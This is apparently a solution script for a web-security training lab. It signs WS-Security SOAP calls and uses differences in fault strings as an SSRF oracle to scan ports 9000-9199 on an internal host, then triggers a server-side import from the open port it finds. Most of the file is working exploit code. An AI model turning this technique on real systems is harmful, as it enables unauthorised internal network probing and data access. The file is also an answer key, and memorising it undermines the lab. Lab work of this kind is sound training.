#!/usr/bin/env python3
"""SOAP-VH-04 solution: ImportService.ValidateSource answers every failure with Client.Validation, but its fault
string names libcurl's error class. Steps:

1. Sign in, create an API key, and sign every ValidateSource and Import call with a WS-Security PasswordDigest
   (Base64(SHA-1(nonce + created + key))) with a new Nonce and a current Created time.
2. Calibrate: a closed port on the unlisted host (${CORP_NET}.187:1, 172.31.93.187 by default; --host overrides it)
   and an unknown host name give different fault strings. If they are the same, there is no oracle and the script
   stops (the patched build).
3. Scan 9000-9199 on the unlisted host: a port whose fault string differs from the closed port's is open.
4. Import from http://<host>:<port>/ (three imports per hour) and wait for the academy to show the solve.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password …

Standard library only. Exit 0 once the academy shows the lab solved; 1 when the patched build gives no signal."""
import argparse
import base64
import datetime
import hashlib
import html
import http.cookiejar
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from xml.etree import ElementTree

LAB = "soap-vh-04-fault-oracle"
PORTS = range(9000, 9200)
NS = "urn:nexalink:import"
CSRF = re.compile(r'name="csrf[-_]token"\s+(?:content|value)="([^"]+)"')
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
WSU = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd"
DIGEST = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordDigest"
B64 = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-soap-message-security-1.0#Base64Binary"


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                                  urllib.request.HTTPCookieProcessor(self.jar))

    def call(self, method: str, path: str, data=None, headers=None, timeout: float = 60):
        body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
        hdrs = dict(headers or {})
        if isinstance(data, dict):
            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
        req = urllib.request.Request(self.base + path, data=body, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=timeout) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str = "/") -> str:
        for _attempt in range(5):
            m = CSRF.search(self.call("GET", path)[1])
            if m:
                return html.unescape(m.group(1))
            time.sleep(2)
        sys.exit(f"no CSRF token on {path}")


def sign_in(app: Client, user: str, password: str) -> str:
    token = app.csrf("/login")
    app.call("POST", "/login", {"username": user, "password": password, "csrf_token": token})
    csrf = app.csrf("/")
    _s, page = app.call("POST", "/settings/api-keys", {"name": "partner import", "csrf_token": csrf})
    m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        for key_id in re.findall(r'/settings/api-keys/(\d+)/revoke', app.call("GET", "/settings/api-keys")[1]):
            app.call("POST", f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
        _s, page = app.call("POST", "/settings/api-keys", {"name": "partner import", "csrf_token": csrf})
        m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        sys.exit("could not create an API key")
    return html.unescape(m.group(1)).strip()


def security(user: str, key: str) -> str:
    nonce = secrets.token_bytes(16)
    created = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    digest = base64.b64encode(hashlib.sha1(nonce + created.encode() + key.encode()).digest()).decode()
    return (f'<wsse:Security xmlns:wsse="{WSSE}" xmlns:wsu="{WSU}"><wsse:UsernameToken>'
            f'<wsse:Username>{html.escape(user)}</wsse:Username><wsse:Password Type="{DIGEST}">{digest}</wsse:Password>'
            f'<wsse:Nonce EncodingType="{B64}">{base64.b64encode(nonce).decode()}</wsse:Nonce>'
            f'<wsu:Created>{created}</wsu:Created></wsse:UsernameToken></wsse:Security>')


def soap(app: Client, user: str, key: str, operation: str, url: str) -> tuple[int, str]:
    env = ('<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
           f'<soap:Header>{security(user, key)}</soap:Header><soap:Body><i:{operation} xmlns:i="{NS}">'
           f'<i:Url>{html.escape(url)}</i:Url></i:{operation}></soap:Body></soap:Envelope>')
    # WS-Security is the authentication: send it without the browser session cookie
    return Client(app.base).call("POST", "/soap/ImportService", env.encode(),
                                 {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{operation}"'})


def answer(body: str) -> str:
    """The faultstring, or "valid" for a successful validation."""
    try:
        root = ElementTree.fromstring(body)
    except ElementTree.ParseError:
        return "unparsable"
    for el in root.iter():
        if el.tag.rsplit("}", 1)[-1] == "faultstring":
            return (el.text or "").strip()
    return "valid"


def solved(academy: Client, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.call("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(1)
    return False


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", required=True)
    ap.add_argument("--academy", required=True)
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    ap.add_argument("--host", default=f"{os.environ.get('CORP_NET', '172.31.93')}.187",
                    help="the unlisted host (BAS-03)")
    args = ap.parse_args()
    host = args.host
    app, academy = Client(args.app), Client(args.academy)
    key = sign_in(app, args.user, args.password)
    print("1. signed in; ValidateSource and Import are signed with PasswordDigest and a fresh nonce")

    closed = answer(soap(app, args.user, key, "ValidateSource", f"http://{host}:1/")[1])
    unknown = answer(soap(app, args.user, key, "ValidateSource", "http://source.nexalink.invalid/")[1])
    print(f"2. closed port: {closed!r}; unknown host: {unknown!r}")
    if closed == unknown:
        print("   the fault string does not change: no oracle")
        return 1

    port = None
    for p in PORTS:
        result = answer(soap(app, args.user, key, "ValidateSource", f"http://{host}:{p}/")[1])
        if result != closed:
            port = p
            print(f"3. {host}:{p} answers differently: {result!r}")
            break
    if port is None:
        print("3. no open port between 9000 and 9199")
        return 1

    status, body = soap(app, args.user, key, "Import", f"http://{host}:{port}/")
    print(f"4. Import from http://{host}:{port}/: HTTP {status} {answer(body)!r}")
    if solved(academy):
        print("solved")
        return 0
    print("the academy does not show the lab solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
